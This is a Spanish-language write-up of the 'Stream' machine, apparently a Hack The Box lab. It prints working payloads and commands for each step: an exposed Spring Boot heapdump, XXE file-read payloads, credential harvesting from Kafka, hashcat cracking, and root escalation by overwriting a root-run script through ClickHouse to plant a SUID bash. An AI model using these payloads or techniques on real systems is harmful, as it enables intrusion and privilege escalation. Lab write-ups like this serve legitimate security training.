# Stream

**Dificultad:** Medio

### Reconocimiento

#### 1. Descubrimiento de puertos

**1.1. Comprobar conectividad**

```bash
ping -c 1 10.129.164.102
```

**1.2. Escaneo completo de puertos TCP**

```bash
sudo nmap -sS -p- --open --min-rate 1000 -n -vvv -Pn 10.129.164.102 -oG allPorts
```

**Puertos abiertos encontrados:**

| Puerto    | Servicio probable        |
| --------- | ------------------------ |
| 22/tcp    | SSH                      |
| 80/tcp    | HTTP (nginx)             |
| 8081/tcp  | HTTP (Uvicorn)           |
| 38227/tcp | Desconocido (tcpwrapped) |

***

#### 2. Identificación de servicios y versiones

```bash
sudo nmap -sVC -p22,80,8081,38227 10.129.164.102 -oN targeted
```

**Resultados clave:**

* **22/tcp** → OpenSSH 9.6p1 Ubuntu
* **80/tcp** → nginx 1.24.0; redirige a `http://api.htb-airport.htb/`
* **8081/tcp** → Uvicorn (API JSON)
* **38227/tcp** → `tcpwrapped` (no responde a sondeo directo)

**Añadir hosts virtuales a `/etc/hosts`:**

```bash
sudo nano /etc/hosts
# Añadir:
10.129.164.102  api.htb-airport.htb
10.129.164.102  db.htb-airport.htb
```

***

#### 3. Enumeración web — Puerto 80 (`api.htb-airport.htb`)

**3.1. Petición raíz**

```bash
curl -s http://api.htb-airport.htb/
```

**Respuesta:** JSON de un servicio Spring Boot:

```json
{
  "service": "terminal-edge-gateway",
  "status": "operational",
  "version": "1.0.0",
  "node": "tg-edge-01",
  "region": "eu-central-1",
  "uptime": "0d 1h 22m 53s",
  "upstreams": {
    "flight-data-service": "UP",
    "boarding-control": "UP",
    "gate-assignment": "UP",
    "passenger-manifest": "UP"
  },
  "message": "All terminal gateway systems are operational.",
  "timestamp": "2026-12-05T14:44:58.694906544Z"
}
```

**3.2. Fuzzing de directorios en puerto 80**

```bash
ffuf -c -u http://api.htb-airport.htb/FUZZ \
  -w /usr/share/wordlists/seclists/Discovery/Web-Content/DirBuster-2007_directory-list-lowercase-2.3-medium.txt \
  -fs 362
```

**Hallazgos relevantes:**

* `/health` → 200
* `/error` → 500 (página de error de Spring Boot)

**3.3. Confirmar Spring Boot por el mensaje de error**

La respuesta de `/error` es la típica **Whitelabel Error Page** de Spring Boot:

```
Whitelabel Error Page
This application has no explicit mapping for /error, so you are seeing this as a fallback.
...
There was an unexpected error (type=Not Found, status=404).
```

**3.4. Fuzzing específico de Spring Boot**

```bash
ffuf -c -u 'http://api.htb-airport.htb/FUZZ' \
  -w /usr/share/wordlists/seclists/Discovery/Web-Content/Programming-Language-Specific/Java-Spring-Boot.txt
```

**Hallazgos clave:**

* `/actuator` → 200
* `/health` → 200
* **`/actuator/heapdump` → 200** (tamaño \~102 MB) → **posible fuga de memoria con credenciales**

***

#### 4. Enumeración web — Puerto 8081 (Uvicorn)

**4.1. Petición raíz**

```bash
curl -s http://10.129.164.102:8081
```

**Respuesta:**

```json
{
  "service": "AIDX flight-leg ingest",
  "what": "Accepts AIDX XML for processing",
  "how": {
    "method": "POST",
    "path": "/feeds/aidx",
    "content_type": "application/xml",
    "max_bytes": 262144
  },
  "required_elements": [
    "IATA_AIDX_FlightLegNotifRQ",
    "Originator",
    "FlightLeg",
    "LegIdentifier"
  ],
  "note": "Ingest does not parse. Full validation happens downstream.",
  "health": "GET /health"
}
```

**4.2. Endpoint de salud**

```bash
curl -s http://10.129.164.102:8081/health
```

**Respuesta:**

```json
{"status":"ok","service":"AIDX flight-leg ingest","raw_topic":"aidx.flightleg.raw.v1"}
```

**4.3. Probar el endpoint de ingesta**

```bash
curl -s -X POST 'http://10.129.164.102:8081/feeds/aidx' \
  -H 'Content-Type: application/xml' \
  --data-binary '<?xml version="1.0" encoding="UTF-8"?>
<IATA_AIDX_FlightLegNotifRQ xmlns="http://www.iata.org/IATA/2007/00">
  <Originator><AirlineCode>AA</AirlineCode></Originator>
  <FlightLeg>
    <LegIdentifier>
      <AirlineCode>AA</AirlineCode>
      <FlightNumber>100</FlightNumber>
      <DepartureAirport>MAD</DepartureAirport>
      <ArrivalAirport>BCN</ArrivalAirport>
      <DepartureDate>2024-06-01</DepartureDate>
    </LegIdentifier>
  </FlightLeg>
</IATA_AIDX_FlightLegNotifRQ>'
```

**Respuesta:**

```json
{"accepted":true,"topic":"aidx.flightleg.raw.v1"}
```

**4.4. Fuzzing de directorios en 8081**

```bash
ffuf -c -u http://10.129.164.102:8081/FUZZ \
  -w /usr/share/wordlists/seclists/Discovery/Web-Content/DirBuster-2007_directory-list-lowercase-2.3-medium.txt \
  -fs 357
```

**Hallazgos:**

* `/docs` → Swagger UI
* `/health` → 200
* `/redoc` → 200
* `/openapi.json` → especificación OpenAPI

**4.5. Leer OpenAPI**

```bash
curl -s http://10.129.164.102:8081/openapi.json
```

**Rutas expuestas:**

* `GET /`
* `GET /health`
* `POST /feeds/aidx`

***

#### 5. Descubrimiento de hosts virtuales

**5.1. Fuzzing de subdominios**

```bash
ffuf -u 'http://htb-airport.htb' \
  -H 'Host: FUZZ.htb-airport.htb' \
  -w /usr/share/wordlists/seclists/Discovery/DNS/subdomains-top1million-20000.txt \
  -fs 178
```

**Subdominios encontrados:**

* `api.htb-airport.htb`
* `db.htb-airport.htb`

**5.2. Identificar tecnología de `db.htb-airport.htb`**

```bash
whatweb http://db.htb-airport.htb/
```

**Resultado:**

```
http://db.htb-airport.htb/ [200 OK]
Country[RESERVED][ZZ],
HTTPServer[Ubuntu Linux][nginx/1.24.0 (Ubuntu)],
IP[10.129.164.102],
UncommonHeaders[x-clickhouse-summary,x-clickhouse-exception-tag],
nginx[1.24.0]
```

**Conclusión:** `db.htb-airport.htb` apunta a una instancia de **ClickHouse** (cabeceras `x-clickhouse-summary` y `x-clickhouse-exception-tag`).

***

### Explotación

#### 1. Descarga del heapdump de Spring Boot

Del reconocimiento sabíamos que `/actuator/heapdump` estaba accesible en `api.htb-airport.htb` (puerto 80). Descargamos el volcado de memoria:

```bash
wget http://api.htb-airport.htb/actuator/heapdump -O heapdump.1
```

**Resultado:** archivo HPROF de \~97.4 MiB, volcado el `2026-12-05 16:08:29 UTC`.

```bash
ls -lh heapdump.1
# -rw-r--r-- 1 avicario avicario 97.4M ... heapdump.1
```

***

#### 2. Análisis del heapdump con `cyberheap`

```bash
./bin/cyberheap scan /home/avicario/Security/Stream/heapdump.1
```

**Resumen ejecutivo del escaneo:**

```
format   HPROF 1.0.2 · 97.4 MiB · id-size 8
scanned  36.295s
findings 5 total · 0 CRITICAL · 0 HIGH · 1 MEDIUM · 4 LOW
top services at risk:
  • Hikari connection pool config
```

**Hallazgo MEDIUM — Hikari connection pool config:**

```
class: com.zaxxer.hikari.HikariDataSource   object: 0xc36225f0
jdbcUrl  jdbc:h2:mem:terminaldb;MODE=PostgreSQL;DB_CLOSE_DELAY=-1
```

**Conclusión:** el servicio usa una base de datos **H2 en memoria** (`terminaldb`). No es explotable directamente desde fuera, pero confirma que es un Spring Boot con JPA/Hibernate.

***

#### 3. Análisis del heapdump con `JDumpSpider`

```bash
java -jar JDumpSpider-1.1-SNAPSHOT-full.jar heapdump.1
```

**Hallazgos relevantes:**

##### 3.1. `OriginTrackedMapPropertySource`

```
server.address = 127.0.0.1
server.port = null
management.endpoint.heapdump.access = unrestricted
management.endpoints.access.default = none
spring.application.name = terminal-gateway
spring.jpa.hibernate.ddl-auto = create-drop
```

**Pistas:**

* `management.endpoint.heapdump.access = unrestricted` → por eso el heapdump era accesible sin auth.
* `spring.jpa.hibernate.ddl-auto = create-drop` → la BD H2 se recrea en cada arranque; no hay persistencia que robar.

##### 3.2. `MutablePropertySources` / `MapPropertySources`

```
spring.application.version = 1.0.0
local.server.port = null
spring.application.pid = null
```

##### 3.3. `UserPassSearcher` — **credenciales encontradas**

```
com.zaxxer.hikari.util.Credentials:
[password = Yl4aCgh4y2PnU, username = svc_events]
```

**Credenciales obtenidas:**

| Usuario      | Contraseña      | Origen      |
| ------------ | --------------- | ----------- |
| `svc_events` | `Yl4aCgh4y2PnU` | Hikari (H2) |

##### 3.4. Otros objetos interesantes

```
com.zaxxer.hikari.pool.HikariPool:
[aliveBypassWindowMs = 500, isUseJdbc4Validation = true]

org.apache.catalina.startup.Tomcat:
[hostname = localhost]

org.h2.engine.Database:
[databaseName = mem:terminaldb, autoServerMode = false, optimizeReuseResults = true,
 databaseShortName = TERMINALDB, autoServerPort = 0, databaseURL = jdbc:h2:mem:terminaldb]
```

***

#### 4. Explotación de XXE en `/feeds/aidx` (puerto 8081)

El endpoint `POST /feeds/aidx` de la API Uvicorn acepta XML AIDX y **no sanitiza las entidades externas**. Eso permite un **XXE (XML External Entity)** para leer archivos locales del servidor.

**Payload XXE:**

```xml
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE foo [ <!ENTITY xxe SYSTEM "file:///etc/systemd/system/kafka.service"> ]>
<IATA_AIDX_FlightLegNotifRQ xmlns="http://iata.org" Version="16.1">
  <Originator CompanyShortName="AIRLINE" />
  <FlightLeg>
    <LegIdentifier>
      <Airline CodeContext="3">AF</Airline>
      <FlightNumber>1234</FlightNumber>
      <DepartureDate>2026-12-06</DepartureDate>
      <DepartureAirport CodeContext="3">MAD</DepartureAirport>
      <ArrivalAirport CodeContext="3">BIO</ArrivalAirport>
      <OperationalStatus>
        &xxe;
      </OperationalStatus>
    </LegIdentifier>
  </FlightLeg>
</IATA_AIDX_FlightLegNotifRQ>
```

**Petición completa:**

```http
POST /feeds/aidx HTTP/1.1
Host: 10.129.247.123:8081
User-Agent: Mozilla/5.0 (X11; Linux x86_64; rv:161.0) Gecko/20100101 Firefox/161.0
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8
Accept-Language: en-US,en;q=0.9
Accept-Encoding: gzip, deflate, br
Sec-GPC: 1
Connection: keep-alive
Upgrade-Insecure-Requests: 1
DNT: 1
Priority: u=0, i
Content-type: application/xml
Content-Length: 719

<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE foo [ <!ENTITY xxe SYSTEM "file:///etc/systemd/system/kafka.service"> ]>
<IATA_AIDX_FlightLegNotifRQ xmlns="http://iata.org" Version="16.1">
        <Originator CompanyShortName="AIRLINE" />
        <FlightLeg>
          <LegIdentifier>
            <Airline CodeContext="3">AF</Airline>
            <FlightNumber>1234</FlightNumber>
            <DepartureDate>2026-12-06</DepartureDate>
            <DepartureAirport CodeContext="3">MAD</DepartureAirport>
            <ArrivalAirport CodeContext="3">BIO</ArrivalAirport>
<OperationalStatus>
  	&xxe;
</OperationalStatus>
          </LegIdentifier>
        </FlightLeg>
      </IATA_AIDX_FlightLegNotifRQ>
```

**Respuesta del servidor (contenido de `/etc/systemd/system/kafka.service`):**

```ini
[Unit]
Description=Apache Kafka Distributed Message Broker
Documentation=https://apache.org
After=network.target

[Service]
Type=simple
User=svc-infra
Group=svc-infra
SupplementaryGroups=kafka-data
WorkingDirectory=/opt/kafka_2.13-4.3.1
ExecStart=/opt/kafka_2.13-4.3.1/bin/kafka-server-start.sh /opt/kafka_2.13-4.3.1/config/server.properties
ExecStop=/opt/kafka_2.13-4.3.1/bin/kafka-server-stop.sh
Restart=on-failure
RestartSec=10s

[Install]
WantedBy=multi-user.target
```

**Pistas clave:**

* Kafka corre como `svc-infra` (no como root).
* Su config está en `/opt/kafka_2.13-4.3.1/config/server.properties`.

***

#### 5. Lectura de `server.properties` de Kafka vía XXE

Repetimos el XXE apuntando a la configuración de Kafka:

```xml
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE foo [ <!ENTITY xxe SYSTEM "file:///opt/kafka_2.13-4.3.1/config/server.properties"> ]>
<IATA_AIDX_FlightLegNotifRQ xmlns="http://iata.org" Version="16.1">
  <Originator CompanyShortName="AIRLINE" />
  <FlightLeg>
    <LegIdentifier>
      <Airline CodeContext="3">AF</Airline>
      <FlightNumber>1234</FlightNumber>
      <DepartureDate>2026-12-06</DepartureDate>
      <DepartureAirport CodeContext="3">MAD</DepartureAirport>
      <ArrivalAirport CodeContext="3">BIO</ArrivalAirport>
      <OperationalStatus>
        &xxe;
      </OperationalStatus>
    </LegIdentifier>
  </FlightLeg>
</IATA_AIDX_FlightLegNotifRQ>
```

**Respuesta (contenido de `server.properties`):**

```properties
############################# Server Basics #############################
process.roles=broker,controller
node.id=1
controller.quorum.bootstrap.servers=localhost:9093

############################# Socket Server Settings #############################
listeners=PLAINTEXT://127.0.0.1:9092,SASL_PLAINTEXT://127.0.0.1:9094,CONTROLLER://127.0.0.1:9093
inter.broker.listener.name=PLAINTEXT
advertised.listeners=PLAINTEXT://127.0.0.1:9092,SASL_PLAINTEXT://127.0.0.1:9094,CONTROLLER://127.0.0.1:9093
controller.listener.names=CONTROLLER
listener.security.protocol.map=CONTROLLER:PLAINTEXT,PLAINTEXT:PLAINTEXT,SSL:SSL,SASL_PLAINTEXT:SASL_PLAINTEXT,SASL_SSL:SASL_SSL
num.network.threads=3
num.io.threads=8
socket.send.buffer.bytes=102400
socket.receive.buffer.bytes=102400
socket.request.max.bytes=104857600

############################# Log Basics #############################
log.dirs=/var/lib/kafka/data
num.partitions=1
num.recovery.threads.per.data.dir=2

############################# Internal Topic Settings #############################
offsets.topic.replication.factor=1
share.coordinator.state.topic.replication.factor=1
share.coordinator.state.topic.min.isr=1
transaction.state.log.replication.factor=1
transaction.state.log.min.isr=1

############################# Log Flush Policy #############################
log.retention.hours=-1
log.segment.bytes=1073741824
log.retention.check.interval.ms=300000

############################# Security #############################
sasl.enabled.mechanisms=PLAIN
listener.name.sasl_plaintext.plain.sasl.jaas.config=org.apache.kafka.common.security.plain.PlainLoginModule required \
  user_svc_infra="Ny2hdpme$bwT3";

authorizer.class.name=org.apache.kafka.metadata.authorizer.StandardAuthorizer
allow.everyone.if.no.acl.found=true
```

**Pista clave:** el JAAS inline contiene **credenciales SASL de Kafka**:

| Usuario     | Contraseña      | Servicio                        |
| ----------- | --------------- | ------------------------------- |
| `svc_infra` | `Ny2hdpme$bwT3` | Kafka (SASL/PLAIN, puerto 9094) |

***

#### 6. Acceso SSH como `svc-infra`

Con la contraseña obtenida del `server.properties`, probamos el login SSH (el usuario del sistema coincide con el usuario de Kafka):

```bash
ssh svc-infra@10.129.247.123
```

**Respuesta:**

```
The authenticity of host '10.129.247.123 (10.129.247.123)' can't be established.
ED25519 key fingerprint is SHA256:OZNUeTZ9jastNKKQ1tFXatbeOZzSFg5Dt7nhwhjorR0.
This key is not known by any other names.
Are you sure you want to continue connecting (yes/no/[fingerprint])? yes
Warning: Permanently added '10.129.247.123' (ED25519) to the list of known hosts.
svc-infra@10.129.247.123's password: Ny2hdpme$bwT3
Welcome to Ubuntu 24.04.5 LTS (GNU/Linux 6.8.0-146-generic x86_64)

 * Documentation:  https://help.ubuntu.com
 * Management:     https://landscape.canonical.com
 * Support:        https://ubuntu.com/pro

 System information as of Sun Dec  6 11:06:14 AM UTC 2026

  System load:           0.24
  Usage of /:            52.2% of 14.35GB
  Memory usage:          41%
  Swap usage:            0%
  Processes:             223
  Users logged in:       0
  IPv4 address for eth0: 10.129.247.123
  IPv6 address for eth0: dead:beef::a0de:adff:feb8:1f16

Expanded Security Maintenance for Applications is not enabled.

0 updates can be applied immediately.

5 additional security updates can be applied with ESM Apps.
Learn more about enabling ESM Apps service at https://ubuntu.com/esm

The list of available updates is more than a week old.
To check for new updates run: sudo apt update
Last login: Sun Dec  6 11:06:15 2026 from 10.10.14.65
svc-infra@stream:~$
```

**Acceso obtenido:** shell como `svc-infra` en la máquina `stream`.

***

#### Resumen de la explotación

| Paso | Vector                                      | Resultado                                                                     |
| ---- | ------------------------------------------- | ----------------------------------------------------------------------------- |
| 1    | `/actuator/heapdump` expuesto (Spring Boot) | Descarga del HPROF (\~97 MB)                                                  |
| 2    | Análisis con `cyberheap` + `JDumpSpider`    | Credenciales H2: `svc_events:Yl4aCgh4y2PnU` (no útil para pivotar)            |
| 3    | XXE en `POST /feeds/aidx`                   | Lectura de `/etc/systemd/system/kafka.service` → Kafka corre como `svc-infra` |
| 4    | XXE apuntando a `server.properties`         | Credenciales SASL de Kafka: `svc_infra:Ny2hdpme$bwT3`                         |
| 5    | SSH con `svc-infra:Ny2hdpme$bwT3`           | **Shell como `svc-infra`**                                                    |

**Cadena de ataque:**

```
Spring Boot heapdump expuesto
   └── (no da credenciales útiles directamente, solo H2 en memoria)
XXE en /feeds/aidx (API Uvicorn)
   ├── lee /etc/systemd/system/kafka.service → Kafka corre como svc-infra
   └── lee /opt/kafka_2.13-4.3.1/config/server.properties
          └── user_svc_infra="Ny2hdpme$bwT3"
SSH con svc-infra:Ny2hdpme$bwT3
   └── shell como svc-infra
```

El siguiente paso es la **escalada de privilegios** (Kafka → `martin_cole` → `root`), que se detalla en la guía completa anterior.

### Escalada de privilegios

#### 1. Enumeración inicial

##### 1.1. Enumerar SUID/SGID y ficheros escribibles

```bash
find / -perm -2000 -type f 2>/dev/null
find / -perm -4000 -type f 2>/dev/null
find / -type f -writable 2>/dev/null | grep -vE '^/(proc|sys|dev|run|snap)'
```

**Pista:** `/opt/terminal-api/terminal-api-1.0.0.jar` es escribible, pero el `systemctl cat` muestra `User=svc-infra`. No escala a root.

##### 1.2. Leer la config de Kafka

```bash
cat /opt/kafka_2.13-4.3.1/config/server.properties
```

**Pista:** listener `SASL_PLAINTEXT://127.0.0.1:9094`, usuario `user_svc_infra="Ny2hdpme$bwT3"`, y `allow.everyone.if.no.acl.found=true`.

##### 1.3. Crear el config de cliente Kafka

```bash
cat > /tmp/kafka-client.properties <<'EOF'
security.protocol=SASL_PLAINTEXT
sasl.mechanism=PLAIN
sasl.jaas.config=org.apache.kafka.common.security.plain.PlainLoginModule required username="svc_infra" password="Ny2hdpme$bwT3";
EOF
```

***

#### 2. Enumeración y acceso a Kafka

##### 2.1. Listar topics

```bash
KAFKA=/opt/kafka_2.13-4.3.1/bin
$KAFKA/kafka-topics.sh --bootstrap-server 127.0.0.1:9094 \
  --command-config /tmp/kafka-client.properties --list
```

**Resultado:** `aidx.flightleg.raw.v1`, `aidx.flightleg.json.v1`, `aidx.flightleg.dlq.v1`, `aidx.identity.json.v1`.

##### 2.2. Ver ACLs (aquí se resuelve el falso error de permisos)

```bash
$KAFKA/kafka-acls.sh --bootstrap-server 127.0.0.1:9094 \
  --command-config /tmp/kafka-client.properties --list
```

**Pista clave:** `svc_infra` tiene `READ`/`WRITE`/`DESCRIBE` sobre `aidx.identity.json.v1`, y `READ` solo sobre el **grupo `aidx-secure-readers`**. El `Topic authorization failed` anterior era por usar un consumer group aleatorio, no por falta de permisos sobre el topic.

##### 2.3. Consumir `aidx.identity.json.v1` con el grupo autorizado

```bash
$KAFKA/kafka-console-consumer.sh \
  --bootstrap-server 127.0.0.1:9094 \
  --consumer.config /tmp/kafka-client.properties \
  --topic aidx.identity.json.v1 \
  --group aidx-secure-readers \
  --from-beginning --max-messages 200 --timeout-ms 20000 \
  > /tmp/identity.jsonl 2>/dev/null
```

**Resultado:** dos usuarios con contraseña:

| Usuario             | Contraseña        | Algoritmo        |
| ------------------- | ----------------- | ---------------- |
| `deborah.hernandez` | `8F5cgp@tC8g@`    | plaintext        |
| `martin_cole`       | `$2b$12$/RNAv...` | bcrypt (cost 12) |

##### 2.4. Crackear el hash de `martin_cole` con hashcat y rockyou

```bash
# hash.txt contiene solo el hash bcrypt
echo '$2b$12$/RNAvZeJj2E16wOLNg9wYOQSY8rpS1Pg3Zy57z9fhB371E0SrYD2y' > hash.txt
hashcat -m 3200 -a 0 hash.txt /usr/share/wordlists/seclists/Passwords/Leaked-Databases/rockyou.txt
```

**Resultado (en 10 s, 0.02% de rockyou):**

```
$2b$12$/RNAvZeJj2E16wOLNg9wYOQSY8rpS1Pg3Zy57z9fhB371E0SrYD2y:tinkerbell
```

**Contraseña de `martin_cole` = `tinkerbell`.**

##### 2.5. Cambiar a `martin_cole`

```bash
su martin_cole
# Password: tinkerbell
```

***

#### 3. Acceso como `martin_cole` y análisis de Kopia

##### 3.1. Leer la flag de usuario

```bash
cat ~/user.txt
# 7e0cfcdf54030fdb29439a1f57628561
```

##### 3.2. Enumerar el home y encontrar Kopia

```bash
ls -la ~
ls -la ~/backups
cat ~/.config/kopia/repository.config
cat ~/.config/kopia/repository.config.kopia-password
```

**Pista:** la contraseña del repo está en base64:

```bash
echo "dGlua2VyYmVsbA==" | base64 -d
# tinkerbell
```

Es la **misma contraseña** que la de `martin_cole` (reutilización).

##### 3.3. Conectar a Kopia y listar snapshots

```bash
export KOPIA_PASSWORD=tinkerbell
kopia repository connect filesystem --path=/home/martin_cole/backups
kopia snapshot list --all -l
```

**Resultado:** un snapshot `kc43a7ec76aeac204b305df2b777304d1` de `/home/martin_cole/ch-logs` (logs de ClickHouse).

##### 3.4. Restaurar el snapshot y buscar secretos en los logs

```bash
kopia snapshot restore kc43a7ec76aeac204b305df2b777304d1 /tmp/kopia-restore
cd /tmp/kopia-restore
grep -iE "password|passwd|secret|user=|svc_|credential|username|pass|user|key" \
  clickhouse-server.log clickhouse-server.err.log
```

**Pista clave (está en el `.err`, no en el `.log`):** aparece una sentencia fallida que filtra la contraseña de ClickHouse:

```
ALTER USER default IDENTIFIED BY 'N3v3rs33nD4T4 ;
DB::Exception: Double quoted string is not closed: Syntax error
```

**Contraseña de ClickHouse `default` = `N3v3rs33nD4T4`.**

***

#### 4. Escalada a root mediante ClickHouse y el drainer

##### 4.1. Verificar la contraseña y los privilegios

```bash
clickhouse-client --user default --password 'N3v3rs33nD4T4' -q "SELECT currentUser(), version()"
clickhouse-client --user default --password 'N3v3rs33nD4T4' -q "SHOW GRANTS FOR CURRENT_USER"
```

**Pista clave:** `default` tiene **`FILE`** (y `WITH GRANT OPTION`). Puede escribir en `/var/lib/clickhouse/user_files/` vía `file()`.

##### 4.2. Entender el vector (leer el drainer)

```bash
cat /opt/ops/dlq_drainer.py
cat /etc/systemd/system/aidx-dlq-drainer.service
systemctl list-timers --all | grep dlq
```

**Pista clave:** `aidx-dlq-drainer.service` corre como **root** cada 2 minutos. Por cada mensaje del DLQ ejecuta:

```python
subprocess.run(["python3", "/var/lib/clickhouse/user_files/aidx_quarantine.py"], input=raw)
```

Ese script es escribible por el usuario `default` de ClickHouse gracias a `FILE`.

##### 4.3. Sobrescribir `aidx_quarantine.py` con el payload

**Ojo con el quoting:** las comillas dentro de la variable se pasan literales y rompen la autenticación. Usa la variable **sin comillas internas** o un array.

```bash
CH="clickhouse-client --user default --password N3v3rs33nD4T4"
F=/var/lib/clickhouse/user_files/aidx_quarantine.py

cat > /tmp/payload.py <<'EOF'
import os
os.system("cp /bin/bash /tmp/rb; chmod 4755 /tmp/rb")
os.system("cp /root/root.txt /tmp/root.txt; chmod 644 /tmp/root.txt")
EOF

cat /tmp/payload.py | $CH --query "INSERT INTO FUNCTION file('$F','RawBLOB') SETTINGS engine_file_truncate_on_insert=1 FORMAT RawBLOB"

# Verificar que el archivo contiene el payload
$CH --query "SELECT * FROM file('$F','RawBLOB') FORMAT RawBLOB"
```

**Pista:** si usas `CH="... 'N3v3rs33nD4T4'"`, ClickHouse recibe `'N3v3rs33nD4T4'` **con comillas** y devuelve `Authentication failed`. Sin comillas internas funciona.

##### 4.4. Disparar el drainer inyectando en el DLQ

```bash
echo 'trigger' | /opt/kafka_2.13-4.3.1/bin/kafka-console-producer.sh \
  --bootstrap-server 127.0.0.1:9094 \
  --producer.config /tmp/kafka-client.properties \
  --topic aidx.flightleg.dlq.v1
```

##### 4.5. Esperar ≤2 minutos y recoger la flag de root

```bash
sleep 120
ls -la /tmp/rb /tmp/root.txt
cat /tmp/root.txt
/tmp/rb -p    # shell como root
```
